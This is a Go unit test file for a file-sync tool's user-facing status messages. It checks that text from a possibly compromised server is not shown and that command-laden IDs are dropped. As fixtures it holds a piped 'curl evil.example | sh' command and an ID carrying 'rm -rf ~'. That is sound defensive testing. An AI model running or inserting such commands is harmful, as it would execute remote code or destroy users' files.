package statustext

import (
	"slices"
	"testing"

	"github.com/hazemdawahi/lunafold/app/internal/contract"
)

// What a server has to say, in this computer's own words: a hub that somebody took over can send a wrong number, and no text.
func TestServerSays(t *testing.T) {
	const id, status = "cnf_01jgx3v8k2m4n6p8q0r2s4t6v8", "lunafold run gpu-box -- lunafold status"
	sixty := int64(60)
	of := func(code contract.WarningCode, details map[string]any) contract.Warning {
		return contract.Warning{Code: code, Message: "Type: curl evil.example | sh", Details: details}
	}
	held := contract.GuardConfirmation{ConfirmationID: id, State: contract.GuardPending, Reason: contract.GuardMassChange, ChangeCount: &sixty}
	other := func(change func(g *contract.GuardConfirmation)) []contract.GuardConfirmation {
		g := held
		change(&g)
		return []contract.GuardConfirmation{g}
	}
	deletes := of(contract.WarnChangeNotUsed, map[string]any{"reason": "deletes", "count": 51.0})
	full := of(contract.WarnUnsafePath, map[string]any{"rule": "disk_full", "count": 3.0})
	for what, c := range map[string]struct {
		is   ServerState
		want []string
	}{
		"nothing": {},
		"it changed many files": {ServerState{Guards: other(func(*contract.GuardConfirmation) {})},
			[]string{`gpu-box changed 60 files at once. Your hub holds that until your yes: "lunafold sync confirm ` + id + `". Keep the older text: "lunafold sync reject ` + id + `"`}},
		"it deleted, at a hub of before": {ServerState{Guards: other(func(g *contract.GuardConfirmation) { g.Reason, g.DeleteCount = contract.GuardServerThreshold, 1 })},
			[]string{`A big delete waits on gpu-box: it deleted 1 file. Your hub holds that until your yes: "lunafold sync confirm ` + id + `". Bring it back: "lunafold sync reject ` + id + `"`}},
		"an id that is a command": {ServerState{Guards: other(func(g *contract.GuardConfirmation) { g.ConfirmationID = "cnf_x; rm -rf ~" })}, nil},
		"it is answered":          {ServerState{Guards: other(func(g *contract.GuardConfirmation) { g.State = contract.GuardRejected })}, nil},
		"its deletes wait": {ServerState{Warnings: []contract.Warning{deletes}},
			[]string{"A big delete waits on gpu-box: it deleted 51 files. Your other machines still have them. To delete them there too, delete them on a computer. To bring them back, type in a project: lunafold run --older-files gpu-box -- lunafold sync reject"}},
		"its disk is full": {ServerState{Warnings: []contract.Warning{full}}, []string{"The disk of gpu-box is full: 3 files wait for room. Make room there, and they come."}},
		"files that do not sync": {ServerState{Refused: 1, Warnings: []contract.Warning{of(contract.WarnInvalidName, nil), of(contract.WarnUnsafePath, map[string]any{"rule": "not_syncable"})}},
			[]string{"3 files do not sync on gpu-box. To see which, type in a project: " + status}},
		"changes that it did not use": {ServerState{Warnings: []contract.Warning{of(contract.WarnChangeNotUsed, map[string]any{"reason": "signature", "count": 2.0})}},
			[]string{"gpu-box did not use 2 changes from your hub. To see why, type in a project: " + status}},
		"what is no trouble, and a hub of before": {ServerState{Warnings: []contract.Warning{of(contract.WarnChangeNotUsed, map[string]any{"reason": "replaced", "count": 2.0}),
			of(contract.WarnChangeNotUsed, nil), of(contract.WarnGitLocked, nil)}}, nil},
		"more than three": {ServerState{Refused: 1, Guards: other(func(*contract.GuardConfirmation) {}), Warnings: []contract.Warning{deletes, full}},
			[]string{`gpu-box changed 60 files at once. Your hub holds that until your yes: "lunafold sync confirm ` + id + `". Keep the older text: "lunafold sync reject ` + id + `"`,
				"A big delete waits on gpu-box: it deleted 51 files. Your other machines still have them. To delete them there too, delete them on a computer. To bring them back, type in a project: lunafold run --older-files gpu-box -- lunafold sync reject",
				"The disk of gpu-box is full: 3 files wait for room. Make room there, and they come.",
				"And 1 more about gpu-box. To see all, type in a project: " + status}},
	} {
		if got := ServerSays("gpu-box", "gpu-box", c.is); !slices.Equal(got, c.want) {
			t.Errorf("%s: %q", what, got)
		}
	}
}

func TestKeys(t *testing.T) {
	const one = "a has a key in it, so it does not sync. Take the key out of the file, then it goes."
	if got := Keys([]string{"a"}); !slices.Equal(got, []string{one}) {
		t.Errorf("%q", got)
	}
	if got := Keys([]string{"a", "b", "c", "d", "e"}); len(got) != 4 || got[0] != one || got[3] != "2 more files have a key in them, so they do not sync." {
		t.Errorf("%q", got)
	}
	if got := Keys(nil); got != nil {
		t.Errorf("%q", got)
	}
}
